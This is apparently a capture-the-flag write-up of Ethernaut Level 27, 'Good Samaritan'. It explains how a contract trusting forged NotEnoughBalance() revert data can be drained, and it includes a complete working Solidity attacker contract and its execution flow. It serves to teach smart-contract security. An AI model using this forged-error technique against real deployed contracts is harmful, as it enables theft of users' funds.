# Ethernaut Level 27 — Good Samaritan

## Introduction

**Good Samaritan** is Level 27 of OpenZeppelin's Ethernaut Web3 CTF.

The objective of this level is to drain all the coins from the Good Samaritan wallet.

At first, the contract looks like a simple donation system. Anyone can request a donation of 10 coins, and if the wallet doesn't have enough coins, it transfers whatever balance is left.

But after inspecting the contracts, I noticed something interesting about how the donation process works.

The `Coin` contract calls a `notify()` function whenever coins are transferred to a smart contract. Since the recipient controls its own `notify()` implementation, it can deliberately revert with a custom error.

The main vulnerability is that the `GoodSamaritan` contract checks the error returned by the donation call but doesn't verify where that error originated.

By making my attacker contract revert with the same `NotEnoughBalance()` error expected by the Wallet, I can trick GoodSamaritan into calling `transferRemainder()` and transferring the entire wallet balance to my contract.

### What this level teaches

- How Solidity custom errors work
- How custom error selectors are generated
- How `try-catch` handles external contract failures
- How revert data is propagated between contracts
- How transaction atomicity rolls back state changes
- How interfaces allow contracts to interact with other contracts
- How external calls can introduce security vulnerabilities
- How malicious contracts can manipulate the error-handling logic of another contract
- Why error handling should not blindly trust revert data

---

## Objective

The goal is to drain the entire Coin balance held by the Good Samaritan Wallet.

The Coin contract initially assigns:

```solidity
balances[wallet_] = 10 ** 6;
```

This means the Wallet starts with:

```text
1,000,000 coins
```

The normal donation process is supposed to work as follows:

1. A user requests a donation.
2. The Wallet attempts to donate 10 coins.
3. If the Wallet genuinely has fewer than 10 coins, it transfers the remaining balance instead.

My objective is to trick this mechanism into transferring all 1,000,000 coins, even though the Wallet has sufficient balance.

---

## 1. Inspecting the Good Samaritan Contract

I first went through the source code provided by the challenge.

The level consists of three main contracts:

- `GoodSamaritan`
- `Coin`
- `Wallet`

There is also an interface called `INotifyable`, which is used when transferring coins to another smart contract.

### Original Source Code

```solidity
// SPDX-License-Identifier: MIT
pragma solidity >=0.8.0 <0.9.0;

import "openzeppelin-contracts-08/utils/Address.sol";

contract GoodSamaritan {
    Wallet public wallet;
    Coin public coin;

    constructor() {
        wallet = new Wallet();
        coin = new Coin(address(wallet));

        wallet.setCoin(coin);
    }

    function requestDonation() external returns (bool enoughBalance) {
        // donate 10 coins to requester
        try wallet.donate10(msg.sender) {
            return true;
        } catch (bytes memory err) {
            if (
                keccak256(abi.encodeWithSignature("NotEnoughBalance()"))
                == keccak256(err)
            ) {
                // send the coins left
                wallet.transferRemainder(msg.sender);
                return false;
            }
        }
    }
}

contract Coin {
    using Address for address;

    mapping(address => uint256) public balances;

    error InsufficientBalance(uint256 current, uint256 required);

    constructor(address wallet_) {
        // one million coins for Good Samaritan initially
        balances[wallet_] = 10 ** 6;
    }

    function transfer(address dest_, uint256 amount_) external {
        uint256 currentBalance = balances[msg.sender];

        // transfer only occurs if balance is enough
        if (amount_ <= currentBalance) {
            balances[msg.sender] -= amount_;
            balances[dest_] += amount_;

            if (dest_.isContract()) {
                // notify contract
                INotifyable(dest_).notify(amount_);
            }
        } else {
            revert InsufficientBalance(currentBalance, amount_);
        }
    }
}

contract Wallet {
    // The owner of the wallet instance
    address public owner;

    Coin public coin;

    error OnlyOwner();
    error NotEnoughBalance();

    modifier onlyOwner() {
        if (msg.sender != owner) {
            revert OnlyOwner();
        }
        _;
    }

    constructor() {
        owner = msg.sender;
    }

    function donate10(address dest_) external onlyOwner {
        // check balance left
        if (coin.balances(address(this)) < 10) {
            revert NotEnoughBalance();
        } else {
            // donate 10 coins
            coin.transfer(dest_, 10);
        }
    }

    function transferRemainder(address dest_) external onlyOwner {
        // transfer balance left
        coin.transfer(dest_, coin.balances(address(this)));
    }

    function setCoin(Coin coin_) external onlyOwner {
        coin = coin_;
    }
}

interface INotifyable {
    function notify(uint256 amount) external;
}
```

I broke down the responsibilities of each contract before attempting the exploit.

### Understanding the deployment sequence

The first thing I checked was how these contracts are connected.

Inside the GoodSamaritan constructor:

```solidity
constructor() {
    wallet = new Wallet();
    coin = new Coin(address(wallet));

    wallet.setCoin(coin);
}
```

The deployment happens in three steps.

**1. Deploy Wallet**

```solidity
wallet = new Wallet();
```

The Wallet constructor executes:

```solidity
constructor() {
    owner = msg.sender;
}
```

Since GoodSamaritan deploys the Wallet, `msg.sender` inside the Wallet constructor is the GoodSamaritan contract address.

Therefore, GoodSamaritan becomes the Wallet's owner.

**2. Deploy Coin**

```solidity
coin = new Coin(address(wallet));
```

The Wallet address is passed to the Coin constructor.

Inside Coin:

```solidity
balances[wallet_] = 10 ** 6;
```

This assigns 1,000,000 coins to the Wallet.

**3. Connect Wallet to Coin**

```solidity
wallet.setCoin(coin);
```

This calls the Wallet's `setCoin()` function and stores the Coin contract reference.

Now the Wallet can interact with the Coin contract.

---

## 2. Understanding the Coin Contract

The Coin contract is responsible for maintaining balances and transferring coins between addresses.

### Balance mapping

```solidity
mapping(address => uint256) public balances;
```

This mapping stores the coin balance of each address.

For example:

| Address | Balance |
|---|---:|
| Wallet | 1,000,000 |
| Attacker | 0 |

Since the mapping is public, Solidity automatically generates a getter function that allows us to check an address's balance.

### Address library

```solidity
using Address for address;
```

The contract imports OpenZeppelin's Address library.

This allows the Coin contract to use:

```solidity
dest_.isContract()
```

The function checks whether the destination address currently has deployed contract code.

This becomes important because the Coin contract behaves differently when sending coins to a smart contract.

### Transfer function

The main logic of Coin is inside:

```solidity
function transfer(address dest_, uint256 amount_) external {
    uint256 currentBalance = balances[msg.sender];

    if (amount_ <= currentBalance) {
        balances[msg.sender] -= amount_;
        balances[dest_] += amount_;

        if (dest_.isContract()) {
            INotifyable(dest_).notify(amount_);
        }
    } else {
        revert InsufficientBalance(currentBalance, amount_);
    }
}
```

I broke this function into smaller parts.

**1. Identify the sender's balance**

```solidity
uint256 currentBalance = balances[msg.sender];
```

`msg.sender` represents the immediate caller of the Coin contract.

When Wallet calls `coin.transfer()`, the sender inside Coin is the Wallet.

Therefore:

```solidity
currentBalance = balances[address(wallet)];
```

**2. Check whether the sender has enough coins**

```solidity
if (amount_ <= currentBalance) {
```

The contract checks whether the requested transfer amount is less than or equal to the sender's current balance.

If the sender doesn't have enough coins, the transfer reverts.

**3. Update the balances**

```solidity
balances[msg.sender] -= amount_;
balances[dest_] += amount_;
```

The sender's balance is decreased, and the recipient's balance is increased.

For example, if Wallet transfers 10 coins:

```text
Wallet:   1,000,000 → 999,990
Attacker: 0         → 10
```

**4. Notify the recipient contract**

```solidity
if (dest_.isContract()) {
    INotifyable(dest_).notify(amount_);
}
```

This is the most important part of the Coin contract.

If the recipient is a smart contract, Coin calls its `notify()` function.

The interface used for this interaction is:

```solidity
interface INotifyable {
    function notify(uint256 amount) external;
}
```

The interface tells Solidity that the destination contract is expected to implement a function called `notify()` that accepts a `uint256`.

However, Coin does not control what happens inside that function.

The recipient contract can implement its own logic, including deliberately reverting the transaction.

This external call is the entry point for our exploit.

**5. Insufficient balance error**

```solidity
else {
    revert InsufficientBalance(currentBalance, amount_);
}
```

If the sender doesn't have enough coins, the transfer reverts with the `InsufficientBalance` custom error.

---

## 3. Understanding the Wallet Contract

The Wallet contract manages the Coin balance and controls the donation process.

### State variables and custom errors

```solidity
address public owner;

Coin public coin;

error OnlyOwner();
error NotEnoughBalance();
```

`owner` stores the address that controls the Wallet.

`coin` stores the reference to the Coin contract.

The Wallet also declares two custom errors:

- `OnlyOwner()` — Used when an unauthorized address tries to access a protected function.
- `NotEnoughBalance()` — Used when the Wallet genuinely has fewer than 10 coins.

### onlyOwner modifier

```solidity
modifier onlyOwner() {
    if (msg.sender != owner) {
        revert OnlyOwner();
    }
    _;
}
```

This modifier restricts access to the Wallet's functions.

The condition checks whether the caller is the Wallet owner.

If the caller is not the owner, the function reverts.

The `_` represents the actual function body.

Since GoodSamaritan is the Wallet's owner, it can call the protected functions.

### donate10()

```solidity
function donate10(address dest_) external onlyOwner {
    if (coin.balances(address(this)) < 10) {
        revert NotEnoughBalance();
    } else {
        coin.transfer(dest_, 10);
    }
}
```

This function attempts to donate 10 coins to the specified recipient.

**1. Check the Wallet's balance**

```solidity
coin.balances(address(this))
```

`address(this)` refers to the Wallet's own address.

The function reads the Wallet's balance from the Coin contract.

**2. Check whether the Wallet has fewer than 10 coins**

```solidity
if (coin.balances(address(this)) < 10)
```

If the Wallet has fewer than 10 coins, it reverts:

```solidity
revert NotEnoughBalance();
```

**3. Transfer 10 coins**

If the Wallet has at least 10 coins, it executes:

```solidity
coin.transfer(dest_, 10);
```

This calls the Coin contract's transfer function.

### transferRemainder()

```solidity
function transferRemainder(address dest_) external onlyOwner {
    coin.transfer(dest_, coin.balances(address(this)));
}
```

This function transfers the entire remaining Coin balance of the Wallet to the specified recipient.

The important part is:

```solidity
coin.balances(address(this))
```

It retrieves the Wallet's current Coin balance.

For example:

| Wallet balance | Amount transferred |
|---:|---:|
| 1,000,000 | 1,000,000 |
| 500 | 500 |
| 10 | 10 |
| 0 | 0 |

This function becomes the target of our exploit.

### setCoin()

```solidity
function setCoin(Coin coin_) external onlyOwner {
    coin = coin_;
}
```

This function sets the Coin contract reference.

GoodSamaritan calls it during deployment to connect the Wallet to the Coin contract.

---

## 4. Understanding requestDonation()

After understanding Coin and Wallet, I moved to the main function in GoodSamaritan.

```solidity
function requestDonation() external returns (bool enoughBalance) {
    try wallet.donate10(msg.sender) {
        return true;
    } catch (bytes memory err) {
        if (
            keccak256(abi.encodeWithSignature("NotEnoughBalance()"))
            == keccak256(err)
        ) {
            wallet.transferRemainder(msg.sender);
            return false;
        }
    }
}
```

This function attempts to donate 10 coins to whoever calls it.

### try-catch

```solidity
try wallet.donate10(msg.sender) {
    return true;
}
```

GoodSamaritan calls the Wallet's `donate10()` function.

If the call succeeds, the function returns `true`.

If the call reverts, execution enters the `catch` block.

### Catching revert data

```solidity
catch (bytes memory err)
```

The `err` variable stores the revert data returned by the failed external call.

This is important because custom errors are encoded into revert data.

### Comparing custom errors

```solidity
keccak256(abi.encodeWithSignature("NotEnoughBalance()"))
    == keccak256(err)
```

This compares the expected `NotEnoughBalance()` error against the actual revert data.

The signature:

```text
NotEnoughBalance()
```

is used to generate the custom error selector.

The important realization is that the comparison only checks the error data.

It does not verify whether the error actually originated from the Wallet.

Another contract can declare the exact same custom error and produce identical revert data.

### Transferring the remaining balance

If the error matches, GoodSamaritan executes:

```solidity
wallet.transferRemainder(msg.sender);
```

This is the vulnerable code path.

Instead of verifying that the Wallet genuinely has insufficient funds, it blindly trusts the matching error and transfers the entire remaining balance.

---

## 5. Identifying the Vulnerability

After understanding all three contracts, I identified the main vulnerability.

The Coin contract calls the recipient's `notify()` function during a transfer:

```solidity
INotifyable(dest_).notify(amount_);
```

Since I control the recipient contract, I can implement this function myself.

I can also declare the same custom error used by Wallet:

```solidity
error NotEnoughBalance();
```

Custom error selectors depend on the error signature, not the contract in which the error is declared.

Therefore, both contracts produce the same selector for:

```text
NotEnoughBalance()
```

My plan was:

1. Create a malicious contract implementing `notify()`.
2. Make `notify()` revert with `NotEnoughBalance()` when it receives 10 coins.
3. Call `requestDonation()` through the malicious contract.
4. Let the forged error reach GoodSamaritan.
5. Trigger `transferRemainder()`.
6. Allow the second notification to succeed so that the entire balance is transferred.

---

## 6. Building the Exploit Contract

Instead of interacting with the vulnerable contract directly, I created another contract that acts as the recipient of the donation.

My exploit contract was:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IGoodSamaritan {
    function requestDonation() external returns (bool);
}

contract GoodSamaritanAttack {

    error NotEnoughBalance();

    IGoodSamaritan public goodSamaritan;

    constructor(address _goodSamaritan) {
        goodSamaritan = IGoodSamaritan(_goodSamaritan);
    }

    function attack() external {
        goodSamaritan.requestDonation();
    }

    function notify(uint256 amount) external {
        if (amount == 10) {
            revert NotEnoughBalance();
        }
    }
}
```

I broke down the important parts before executing the attack.

### Declaring the custom error

```solidity
error NotEnoughBalance();
```

I declared the exact same custom error signature used by the original Wallet contract.

Because both errors have the same signature, they generate the same four-byte selector.

This allows my contract to produce revert data that GoodSamaritan mistakenly accepts as the Wallet's `NotEnoughBalance()` error.

### Connecting to GoodSamaritan

```solidity
interface IGoodSamaritan {
    function requestDonation() external returns (bool);
}
```

I created an interface containing the function I needed to call on the original GoodSamaritan contract.

Then I declared:

```solidity
IGoodSamaritan public goodSamaritan;
```

This stores a reference to the existing challenge instance.

### Constructor

```solidity
constructor(address _goodSamaritan) {
    goodSamaritan = IGoodSamaritan(_goodSamaritan);
}
```

The constructor accepts the address of my Ethernaut Good Samaritan instance.

The address is converted into an `IGoodSamaritan` contract reference.

This connects my attacker contract to the actual challenge contract.

### attack()

```solidity
function attack() external {
    goodSamaritan.requestDonation();
}
```

This function starts the exploit.

Instead of calling `requestDonation()` directly from my wallet, I call it through the attacker contract.

This ensures that GoodSamaritan sees the attacker contract as `msg.sender`.

Consequently, the donation recipient becomes my malicious contract.

### notify()

```solidity
function notify(uint256 amount) external {
    if (amount == 10) {
        revert NotEnoughBalance();
    }
}
```

This is the most important part of the exploit.

When Coin transfers 10 coins to my attacker contract, it calls:

```solidity
notify(10);
```

The condition is true, so my contract deliberately reverts with:

```solidity
revert NotEnoughBalance();
```

This produces the same custom error selector expected by GoodSamaritan.

However, when the remaining balance is transferred, the notification receives:

```solidity
notify(1000000);
```

The condition is now false.

Therefore, the second notification does not revert, allowing the transfer to complete successfully.

The `amount == 10` condition is essential because it makes the first notification fail while allowing the second notification to succeed.

---

## 7. Understanding the First Transfer and Revert

Before executing the exploit, I traced what happens when `attack()` is called.

The execution begins inside:

```solidity
function attack() external {
    goodSamaritan.requestDonation();
}
```

GoodSamaritan then executes:

```solidity
try wallet.donate10(msg.sender) {
    return true;
}
```

Since `msg.sender` inside GoodSamaritan is my attacker contract, it calls:

```solidity
wallet.donate10(attackerAddress);
```

Wallet checks its balance.

Since it has 1,000,000 coins, the balance check passes.

It then calls:

```solidity
coin.transfer(attackerAddress, 10);
```

Inside Coin, the following balance updates temporarily occur:

```solidity
balances[msg.sender] -= amount_;
balances[dest_] += amount_;
```

The temporary balances become:

```text
Wallet:   999,990
Attacker: 10
```

Coin then checks whether the recipient is a contract.

Since my attacker is a smart contract, it executes:

```solidity
INotifyable(dest_).notify(10);
```

My attacker's `notify()` function executes and deliberately reverts:

```solidity
revert NotEnoughBalance();
```

### Revert propagation

The revert travels backwards through the external calls:

```text
Attacker.notify(10)
        |
        v
Reverts with NotEnoughBalance()
        |
        v
Coin.transfer() reverts
        |
        v
Wallet.donate10() reverts
        |
        v
GoodSamaritan catches the revert
```

### Transaction atomicity

One important concept here is transaction atomicity.

When the first transfer reverts, all state changes made during that failed call are rolled back.

Therefore, the temporary balance changes disappear.

The balances return to:

```text
Wallet:   1,000,000
Attacker: 0
```

However, the overall transaction does not necessarily revert because GoodSamaritan catches the failed external call using `try-catch`.

Execution continues inside its `catch` block.

---

## 8. Triggering transferRemainder()

After catching the revert, GoodSamaritan executes:

```solidity
catch (bytes memory err) {
    if (
        keccak256(abi.encodeWithSignature("NotEnoughBalance()"))
        == keccak256(err)
    ) {
        wallet.transferRemainder(msg.sender);
        return false;
    }
}
```

The revert data from my attacker contract contains the same custom error selector expected by GoodSamaritan.

Therefore, the comparison succeeds.

GoodSamaritan now executes:

```solidity
wallet.transferRemainder(msg.sender);
```

Since `msg.sender` is still my attacker contract, the call becomes:

```solidity
wallet.transferRemainder(attackerAddress);
```

This is exactly what I wanted.

The Wallet's `transferRemainder()` function executes:

```solidity
coin.transfer(
    dest_,
    coin.balances(address(this))
);
```

At this point, the first transfer has already been rolled back.

Therefore, the Wallet still holds:

```text
1,000,000 coins
```

The Wallet now attempts to transfer all 1,000,000 coins to my attacker contract.

---

## 9. Completing the Exploit

The Coin contract receives the second transfer request:

```solidity
coin.transfer(attackerAddress, 1000000);
```

It checks the Wallet's balance.

The Wallet has exactly 1,000,000 coins, so the balance check passes.

The balance updates now occur:

```solidity
balances[msg.sender] -= amount_;
balances[dest_] += amount_;
```

The balances become:

```text
Wallet:   0
Attacker: 1,000,000
```

Coin checks whether the destination is a contract and calls:

```solidity
INotifyable(dest_).notify(1000000);
```

This time, my attacker's `notify()` function receives:

```solidity
amount = 1000000;
```

The condition:

```solidity
if (amount == 10)
```

is false.

Therefore, no revert occurs.

The second transfer completes successfully.

The entire Wallet balance has now been transferred to my attacker contract.

### Why the amount check is important

If I had written:

```solidity
function notify(uint256 amount) external {
    revert NotEnoughBalance();
}
```

the second notification would also revert.

Since `transferRemainder()` is executed outside the original `try` block, that second revert would propagate and cause the entire attack transaction to revert.

The `amount == 10` condition ensures that only the first notification deliberately fails.

---

## 10. Complete Exploit Execution Flow

The complete execution sequence is:

```text
Deploy GoodSamaritanAttack
          |
          v
Call attack()
          |
          v
GoodSamaritan.requestDonation()
          |
          v
Wallet.donate10(attacker)
          |
          v
Coin.transfer(attacker, 10)
          |
          v
Attacker.notify(10)
          |
          v
Revert NotEnoughBalance()
          |
          v
Coin.transfer() reverts
          |
          v
Wallet.donate10() reverts
          |
          v
GoodSamaritan catches the error
          |
          v
Error selector matches
          |
          v
Wallet.transferRemainder(attacker)
          |
          v
Coin.transfer(attacker, 1000000)
          |
          v
Attacker.notify(1000000)
          |
          v
Condition is false
          |
          v
Transfer succeeds
          |
          v
Wallet balance = 0
Attacker balance = 1000000
```

---

## 11. Deploying and Executing the Exploit

After completing the exploit contract, I deployed it using the address of my existing Ethernaut Good Samaritan instance.

The constructor:

```solidity
constructor(address _goodSamaritan)
```

expects the target GoodSamaritan contract address.

I supplied my challenge instance address during deployment.

This connected my attacker contract to the vulnerable instance.

After deployment, I called:

```solidity
attack()
```

This initiated the entire sequence:

1. The attacker called `requestDonation()`.
2. The first donation attempt triggered `notify(10)`.
3. The attacker forged the `NotEnoughBalance()` error.
4. GoodSamaritan caught the error and called `transferRemainder()`.
5. The second notification received 1,000,000 coins and did not revert.
6. The entire balance was transferred to the attacker contract.

I could verify the resulting balance by checking:

```solidity
coin.balances(address(wallet))
```

and:

```solidity
coin.balances(address(attacker))
```

The expected result was:

```text
Wallet balance:   0
Attacker balance: 1,000,000
```

After verifying the result, I submitted the instance in Ethernaut.

---

## 12. Completing the Level

The main thing I learned from this level was that **revert data should not be blindly trusted**.

GoodSamaritan assumed that receiving the `NotEnoughBalance()` error meant its Wallet genuinely had insufficient funds.

However, another contract could produce the exact same custom error.

By controlling the recipient's `notify()` function, I was able to make the donation call fail with a forged error, trigger the fallback donation mechanism, and receive the entire remaining balance.

The vulnerability was not in the Coin balance calculation itself. It was in how GoodSamaritan interpreted and trusted the error returned by an external contract call.

---

## Level 27 — Completed ✅
